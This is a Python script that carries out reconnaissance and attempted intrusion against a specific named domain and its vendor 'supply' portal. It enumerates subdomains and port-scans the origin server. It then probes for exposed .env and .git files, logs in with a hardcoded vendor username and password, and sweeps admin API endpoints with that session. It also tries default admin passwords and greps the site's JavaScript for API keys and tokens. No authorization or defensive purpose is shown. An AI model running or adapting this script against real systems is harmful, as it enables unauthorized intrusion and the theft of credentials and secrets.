import json, ssl, socket, time, urllib.request, urllib.error, http.cookiejar, re, subprocess

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE

def show(*a):
    print(*a, flush=True)

def call(url, method=None, data=None, headers=None, timeout=20, follow=True):
    h = {'User-Agent': UA, 'Accept': '*/*'}
    if headers: h.update(headers)
    body = None
    if data is not None:
        body = json.dumps(data).encode(); h.setdefault('Content-Type', 'application/json')
    req = urllib.request.Request(url, data=body, headers=h, method=method or ('POST' if body is not None else 'GET'))
    op = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
    if not follow:
        class NoRedir(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k): return None
        op = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx), NoRedir)
    try:
        r = op.open(req, timeout=timeout)
        b = r.read()[:30000]
        return r.status, dict(r.headers), b, r.geturl()
    except urllib.error.HTTPError as e:
        try: b = e.read()[:30000]
        except Exception: b = b''
        return e.code, dict(e.headers or {}), b, url
    except Exception as e:
        return -1, {}, repr(e).encode(), url

def snip(b, n=300):
    return b.decode('utf-8', 'replace').replace('\n', ' ')[:n]

# ---------- 1. DNS for niuresourcenet.cn family ----------
ROOT = 'niuresourcenet.cn'
NAMES = ['', 'www', 'api', 'admin', 'supply', 'app', 'panel', 'dashboard', 'deploy', 'ingest', 'upload',
         'worker', 'gate', 'proxy', 'test', 'dev', 'staging', 'old', 'mail', 'ns1', 'ns2', 'cdn', 'static',
         'files', 's3', 'oss', 'console', 'vendor', 'portal', 'nonoai', 'niu', 'niuniuniu', 'hk', 'v2',
         'beta', 'prod', 'gray', 'stage', 'log', 'logs', 'monitor', 'status', 'metrics', 'grafana', 'prom',
         'git', 'ci', 'registry', 'auth', 'sso', 'login', 'new', 'ns', 'mx', 'site', 'web', 'open']
resolved = {}
show('==== DNS (getaddrinfo) ====')
for n in NAMES:
    h = (n + '.' + ROOT) if n else ROOT
    try:
        ips = sorted(set(x[4][0] for x in socket.getaddrinfo(h, 443, proto=socket.IPPROTO_TCP)))
    except Exception as e:
        ips = []
    if ips:
        resolved[h] = ips
        show('DNS', h, ips)
show('DNS_RESOLVED_COUNT', len(resolved), flush=True)

# DoH for MX/NS/TXT + subdomains via crt.sh
show('==== DoH records ====')
for nm, tp in [(ROOT, 'NS'), (ROOT, 'MX'), (ROOT, 'TXT'), (ROOT, 'A'), ('supply.' + ROOT, 'A'), ('www.' + ROOT, 'A'), ('api.' + ROOT, 'A')]:
    st, hh, b, _ = call('https://cloudflare-dns.com/dns-query?name=%s&type=%s' % (nm, tp), headers={'Accept': 'application/dns-json'}, timeout=20)
    try:
        j = json.loads(b)
        ans = [(x.get('data')) for x in j.get('Answer', [])]
        show('DOH', nm, tp, st, ans[:10])
    except Exception:
        show('DOH', nm, tp, st, snip(b, 200))

show('==== crt.sh ====')
st, hh, b, _ = call('https://crt.sh/?q=%25.' + ROOT + '&output=json', timeout=60)
names = set()
try:
    j = json.loads(b)
    for x in j:
        for nmv in (x.get('name_value') or '').split('\n'):
            nmv = nmv.strip().lower()
            if nmv: names.add(nmv)
    show('CRT_COUNT', len(names))
    show('CRT_NAMES', sorted(names)[:150])
except Exception as e:
    show('CRT_ERR', st, snip(b, 300))

# ---------- 2. HTTP probe of resolved hosts ----------
show('==== HTTP family probes ====')
for h in sorted(resolved.keys()):
    for scheme in ('https', 'http'):
        try:
            st, hd, b, final = call('%s://%s/' % (scheme, h), timeout=15, follow=True)
            srv = hd.get('Server') or hd.get('server'); loc = hd.get('Location') or hd.get('location')
            ct = (hd.get('Content-Type') or hd.get('content-type') or '')[:40]
            title = re.search(rb'<title[^>]*>(.*?)</title>', b, re.S|re.I)
            title = title.group(1).decode('utf-8', 'replace')[:80] if title else ''
            show('HTTP', scheme, h, st, len(b), 'srv=%s' % srv, 'loc=%s' % loc, 'ct=%s' % ct, 'title=%s' % title, 'final=%s' % final)
            show('   body:', snip(b, 200))
        except Exception as e:
            show('HTTP', scheme, h, 'ERR', repr(e)[:120])

# TLS cert SAN of supply + apex
show('==== TLS certs ====')
for h in ['supply.' + ROOT, ROOT, 'www.' + ROOT]:
    try:
        c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
        with socket.create_connection((h, 443), timeout=10) as s:
            with c.wrap_socket(s, server_hostname=h) as ss:
                cert = ss.getpeercert()
                show('CERT', h, cert.get('subject'), cert.get('issuer'), cert.get('subjectAltName'))
    except Exception as e:
        show('CERT', h, 'ERR', repr(e)[:100])

# ---------- 3. Port scan origin IP ----------
show('==== PORTS origin ====')
try:
    ip = socket.gethostbyname('supply.' + ROOT)
except Exception:
    ip = '121.52.255.246'
show('IP', ip)
openp = []
for p in [21, 22, 80, 443, 3000, 4000, 5000, 5432, 6379, 8080, 8443, 9000, 9200, 2375, 6443, 27017, 11434, 8000, 3001, 5001]:
    s = socket.socket(); s.settimeout(2.5)
    try:
        if s.connect_ex((ip, p)) == 0:
            openp.append(p)
    except Exception:
        pass
    s.close()
show('OPEN_PORTS', openp)

# origin via Host header (http)
show('==== ORIGIN HOST HEADER ====')
for hosthdr in ['supply.' + ROOT, ROOT, 'www.' + ROOT]:
    r = subprocess.run(['curl', '-s', '-m', '12', '-D', '-', '-o', '-', '-H', 'Host: ' + hosthdr, 'http://' + ip + '/'], capture_output=True, timeout=20)
    out = r.stdout.decode('utf-8', 'replace')
    show('ORIGIN http', hosthdr, '->', out[:400].replace('\n', ' | '))
for hosthdr in ['supply.' + ROOT, ROOT]:
    r = subprocess.run(['curl', '-s', '-k', '-m', '12', '-D', '-', '-o', '-', '--resolve', '%s:443:%s' % (hosthdr, ip), 'https://%s/' % hosthdr], capture_output=True, timeout=20)
    out = r.stdout.decode('utf-8', 'replace')
    show('ORIGIN https', hosthdr, '->', out[:400].replace('\n', ' | '))

# ---------- 4. supply endpoint sweep (anon) ----------
B = 'https://supply.' + ROOT
show('==== SUPPLY ANON SWEEP ====')
ANON_PATHS = ['/api/status', '/api/setup', '/api/pricing', '/api/models', '/api/notice', '/api/about', '/api/group',
              '/api/verification', '/api/oauth/state', '/api/ratio_config', '/api/ratio', '/api/invite_code',
              '/openapi.json', '/api/openapi.json', '/docs', '/api/docs', '/swagger', '/swagger.json', '/api/swagger.json', '/redoc',
              '/.env', '/.env.local', '/.git/config', '/robots.txt', '/sitemap.xml', '/manifest.json', '/version',
              '/api/version', '/api/uptime', '/api/health', '/healthz', '/api/deployments/search', '/api/deployments/settings',
              '/api/deployments/hardware-types', '/api/deployments/available-replicas', '/api/models/search',
              '/api/prefill_group', '/api/vendors/', '/api/vendor/channel', '/api/vendor/sub_vendors', '/api/vendor/log',
              '/api/channel/', '/api/channel/models', '/api/option/', '/api/user/', '/api/log/', '/api/token/',
              '/api/v1/user', '/api/v3/user', '/api/v4/user', '/api/sa', '/api/service-account', '/api/deploy', '/api/ingest',
              '/api/vertex', '/api/accounts', '/api/projects', '/api/worker', '/api/supply', '/api/niuniuniu']
for p in ANON_PATHS:
    st, hd, b, final = call(B + p, timeout=15, follow=False)
    show('ANON', p, st, len(b), 'ct=%s' % (hd.get('Content-Type') or hd.get('content-type') or '')[:30], 'loc=%s' % (hd.get('Location') or hd.get('location')), '|', snip(b, 220))

# JS + maps
show('==== SUPPLY JS/MAPS ====')
for p in ['/static/js/index.00b8e4f21e.js.map', '/static/js/1738.7a9e9db1fa.js.map', '/static/js/ch_94.5994490e2d.js.map',
          '/static/js/ch_7536.493654ef1f.js.map', '/static/js/index.00b8e4f21e.js', '/static/js/1738.7a9e9db1fa.js',
          '/static/css/index.1c036545a2.css', '/asset-manifest.json', '/static/.vite/manifest.json']:
    st, hd, b, final = call(B + p, timeout=20, follow=False)
    show('JS', p, st, len(b), 'ct=%s' % (hd.get('Content-Type') or hd.get('content-type') or '')[:30], '|', snip(b, 120))

# ---------- 5. login as m.walker (vendor acct) + authed sweep ----------
show('==== SUPPLY VENDOR SESSION ====')
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
def acall(url, method=None, data=None, headers=None, timeout=20, follow=True):
    h = {'User-Agent': UA, 'Accept': '*/*'}
    if headers: h.update(headers)
    body = None
    if data is not None:
        body = json.dumps(data).encode(); h.setdefault('Content-Type', 'application/json')
    req = urllib.request.Request(url, data=body, headers=h, method=method or ('POST' if body is not None else 'GET'))
    try:
        r = op.open(req, timeout=timeout); return r.status, dict(r.headers), r.read()[:30000]
    except urllib.error.HTTPError as e:
        try: b = e.read()[:30000]
        except Exception: b = b''
        return e.code, dict(e.headers or {}), b
    except Exception as e:
        return -1, {}, repr(e).encode()

H_ORIG = {'Origin': B, 'Referer': B + '/vendor/sign-in'}
st, hd, b = acall(B + '/api/user/login', data={'username': 'm.walker', 'password': 'Sxe7pQ2mZ9vK4w'}, headers=H_ORIG)
show('LOGIN', st, 'cookies=%s' % [c.name for c in cj], snip(b, 300))
uid = ''
try:
    j = json.loads(b); uid = str(j.get('data', {}).get('id', ''))
except Exception:
    pass
show('UID', uid)
UH = {'New-Api-User': uid, 'Referer': B + '/'}
for p in ['/api/user/self', '/api/user/self/groups', '/api/user/models', '/api/vendor/channel?p=0&page_size=100',
          '/api/vendor/channel/model_options?group=default', '/api/vendor/channel/proxy_options?group=default&proxy_type=1',
          '/api/vendor/sub_vendors?p=0&page_size=100', '/api/vendor/log?p=0&page_size=20', '/api/invite_code',
          '/api/channel/?p=0&page_size=100', '/api/channel/models', '/api/option/', '/api/user/?p=0&page_size=50',
          '/api/log/?p=0&page_size=10', '/api/deployments/search', '/api/deployments/settings', '/api/models/search',
          '/api/token/?p=0&page_size=50', '/api/pricing', '/api/vendor/channel/1', '/api/vendor/channel?p=0&page_size=100&vendor_id=1',
          '/api/vendor/channel?p=0&page_size=100&all=true', '/api/vendor/channel?p=0&page_size=100&uid=1']:
    st, hd, b = acall(B + p, headers=UH)
    show('VEND', p, st, len(b), '|', snip(b, 300))

# ---------- 6. default creds ----------
show('==== DEFAULT CREDS ====')
for u, pw in [('admin', 'admin123456'), ('root', '123456'), ('admin', '123456'), ('admin', 'admin'), ('admin', '12345678'), ('admin', 'admin123')]:
    cj2 = http.cookiejar.CookieJar()
    op2 = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj2), urllib.request.HTTPSHandler(context=ctx))
    req = urllib.request.Request(B + '/api/user/login', data=json.dumps({'username': u, 'password': pw}).encode(),
                                 headers={'Content-Type': 'application/json', 'User-Agent': UA, 'Origin': B, 'Referer': B + '/login'})
    try:
        r = op2.open(req, timeout=15); b = r.read()[:800]; st = r.status
    except urllib.error.HTTPError as e:
        b = e.read()[:800]; st = e.code
    except Exception as e:
        b = repr(e).encode(); st = -1
    show('LOGIN', u, pw, st, snip(b, 180))
    time.sleep(0.7)

show('==== REGISTER/OTHER ====')
st, hd, b = call(B + '/api/vendor/register', method='GET', timeout=15)
show('GET vendor/register', st, snip(b, 200))
st, hd, b = call(B + '/api/user/register', method='GET', timeout=15)
show('GET user/register', st, snip(b, 200))

# ---------- 7. grep JS for keys/secrets ----------
show('==== JS KEY GREP ====')
for p in ['/static/js/index.00b8e4f21e.js', '/static/js/1738.7a9e9db1fa.js']:
    st, hd, b, _ = call(B + p, timeout=25)
    s = b.decode('utf-8', 'replace')
    for pat in [r'sk-[A-Za-z0-9]{16,}', r'AIza[0-9A-Za-z_\-]{30,}', r'JQQJ99[A-Za-z0-9]{20,}', r'sk-ant-[A-Za-z0-9\-]{20,}',
                r'xai-[A-Za-z0-9]{20,}', r'sk-or-v1-[a-f0-9]{40,}', r'ghp_[A-Za-z0-9]{30,}', r'eyJ[A-Za-z0-9_\-]{20,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}',
                r'GOCSPX-[A-Za-z0-9_\-]{10,}', r'niuresourcenet[^"\']{0,40}']:
        mm = re.findall(pat, s)
        if mm:
            show('GREP', p, pat, list(dict.fromkeys(mm))[:8])

print('RELAY245828 MARKER', int(time.time()), flush=True)
print('RELAY245828 DONE', flush=True)
